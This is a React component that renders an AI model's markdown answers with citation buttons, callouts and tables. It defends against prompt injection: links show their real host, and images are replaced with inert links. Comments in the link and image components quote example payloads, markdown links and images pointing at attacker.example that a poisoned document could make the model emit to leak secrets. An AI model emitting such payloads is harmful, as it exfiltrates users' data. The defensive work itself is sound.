import { createContext, memo, useContext, useMemo } from 'react'
import Markdown, { type Components } from 'react-markdown'
import remarkGfm from 'remark-gfm'
import { AlertTriangle, CheckCircle2, Info, Megaphone } from 'lucide-react'
import { remarkCitations } from './markdown/remarkCitations'
import { remarkCallouts } from './markdown/remarkCallouts'
import type { Citation } from './types'

/* Module-level constants, not inline literals: react-markdown re-runs the
   whole parse when `remarkPlugins` or `components` change identity, so
   defining these in the render body would re-parse the answer on every
   render — the exact cost this file is arranged to avoid. */
const PLUGINS = [remarkGfm, remarkCallouts, remarkCitations]

/* Two contexts rather than props, and this is the load-bearing decision in
   this file.

   Clicking a citation changes `activeCite`. If that were a prop on the
   markdown body, React would re-render it and react-markdown would re-parse
   the entire answer on every click — visible jank on a long answer. Passing
   it through context instead means the memoized <Body> never re-renders,
   while the handful of <sup> consumers inside it do. Context deliberately
   pierces memo; that's the mechanism being used, not a leak. */
const CiteData = createContext<{
  citations: Citation[]
  onCite: (n: number) => void
}>({ citations: [], onCite: () => {} })

const ActiveCite = createContext<number | null>(null)

function CitationRef({ n }: { n: number }) {
  const { citations, onCite } = useContext(CiteData)
  const active = useContext(ActiveCite) === n
  const src = citations.find((c) => c.index === n)

  /* No matching source. This happens legitimately mid-stream: the raw token
     stream carries the model's own marker numbers, and the backend only sends
     the renumbered set with the final "done" event. Rendering a marker with
     nothing behind it would show the user a reference to evidence that may
     not exist — so render nothing until the citation is real. */
  if (!src) return null

  return (
    <sup data-cite={n}>
      <button
        type="button"
        onClick={() => onCite(n)}
        data-active={active || undefined}
        aria-label={`Source ${n}: ${src.filename}, page ${src.page_number}. Show excerpt.`}
      >
        {n}
      </button>
    </sup>
  )
}

const CALLOUT_ICONS = {
  note: Info,
  important: Megaphone,
  warning: AlertTriangle,
  success: CheckCircle2,
} as const

type MdProps = { children?: React.ReactNode; node?: unknown } & Record<string, unknown>

/* <sup> in the tree can only have come from remarkCitations — markdown has no
   superscript syntax and raw HTML is disabled — but the guard keeps this
   component honest if that ever changes. */
function Sup({ node: _node, children, ...rest }: MdProps) {
  const n = Number(rest['data-cite'])
  if (!Number.isFinite(n)) return <sup {...rest}>{children}</sup>
  return <CitationRef n={n} />
}

function Div({ node: _node, children, ...rest }: MdProps) {
  const kind = rest['data-callout'] as keyof typeof CALLOUT_ICONS | undefined
  if (!kind || !CALLOUT_ICONS[kind]) return <div {...rest}>{children}</div>

  const Icon = CALLOUT_ICONS[kind]
  return (
    <div data-callout={kind} role="note">
      <Icon aria-hidden="true" />
      <div data-callout-body>{children}</div>
    </div>
  )
}

/* A wide table must scroll inside its own box — otherwise a fee table with
   six columns makes the entire conversation scroll sideways on a phone.
   tabIndex + role make that scroll container reachable by keyboard, which an
   overflow div otherwise is not. */
function Table({ node: _node, children, ...rest }: MdProps) {
  return (
    <div data-table-scroll tabIndex={0} role="region" aria-label="Table">
      <table {...rest}>{children}</table>
    </div>
  )
}

/* The host a link really goes to, or null for a link that is not http(s). */
function linkHost(href?: string): string | null {
  if (!href) return null
  try {
    const url = new URL(href)
    return url.protocol === 'http:' || url.protocol === 'https:' ? url.host : null
  } catch {
    return null
  }
}

/* react-markdown already refuses javascript:/data: URLs via its default
   urlTransform. Links also show where they go (M-26): a poisoned document
   can make the model write `[University portal](https://attacker.example/?d=…)`,
   and the link text is all a reader would see. The real host follows the
   text unless the text already is the URL. */
function Link({ node: _node, children, ...rest }: MdProps & { href?: string }) {
  const href = rest.href
  const host = linkHost(href)
  const isBareUrl = children === href || (Array.isArray(children) && children.length === 1 && children[0] === href)
  return (
    <a {...rest} target="_blank" rel="noopener noreferrer nofollow" title={href}>
      {children}
      {host && !isBareUrl && (
        <span data-link-host style={{ marginLeft: '0.25em', fontSize: '0.8em', opacity: 0.7 }}>
          ↗ {host}
        </span>
      )}
    </a>
  )
}

/* Model output is untrusted: the answer is built from documents, and a
   prompt-injected one can ask for `![](https://attacker.example/?q=<secret>)`.
   A rendered <img> fetches that URL with no click, which is a data leak
   (P1-10). So an image becomes a plain link that loads nothing until the
   user opens it. The CSP in vercel.json (img-src 'self') is the second layer. */
function ImageAsLink({ src, alt }: MdProps & { src?: string; alt?: string }) {
  if (!src) return null
  return (
    <a href={src} target="_blank" rel="noopener noreferrer nofollow" data-blocked-image>
      [image: {alt || 'untitled'}]
    </a>
  )
}

const COMPONENTS = { sup: Sup, div: Div, table: Table, a: Link, img: ImageAsLink } as Components

/* Depends on `text` alone. Everything interactive arrives by context, so a
   completed answer is parsed exactly once no matter how many times the user
   clicks its citations.

   Partial markdown during streaming is fine and needs no special handling:
   an unclosed ** renders as literal asterisks for one frame and resolves
   itself on the next token. */
const Body = memo(function Body({ text }: { text: string }) {
  return (
    <Markdown remarkPlugins={PLUGINS} components={COMPONENTS}>
      {text}
    </Markdown>
  )
})

export function AnswerBody({
  text,
  citations,
  activeCite,
  onCite,
}: {
  text: string
  citations: Citation[]
  activeCite: number | null
  onCite: (n: number) => void
}) {
  const data = useMemo(() => ({ citations, onCite }), [citations, onCite])
  return (
    <CiteData.Provider value={data}>
      <ActiveCite.Provider value={activeCite}>
        <Body text={text} />
      </ActiveCite.Provider>
    </CiteData.Provider>
  )
}
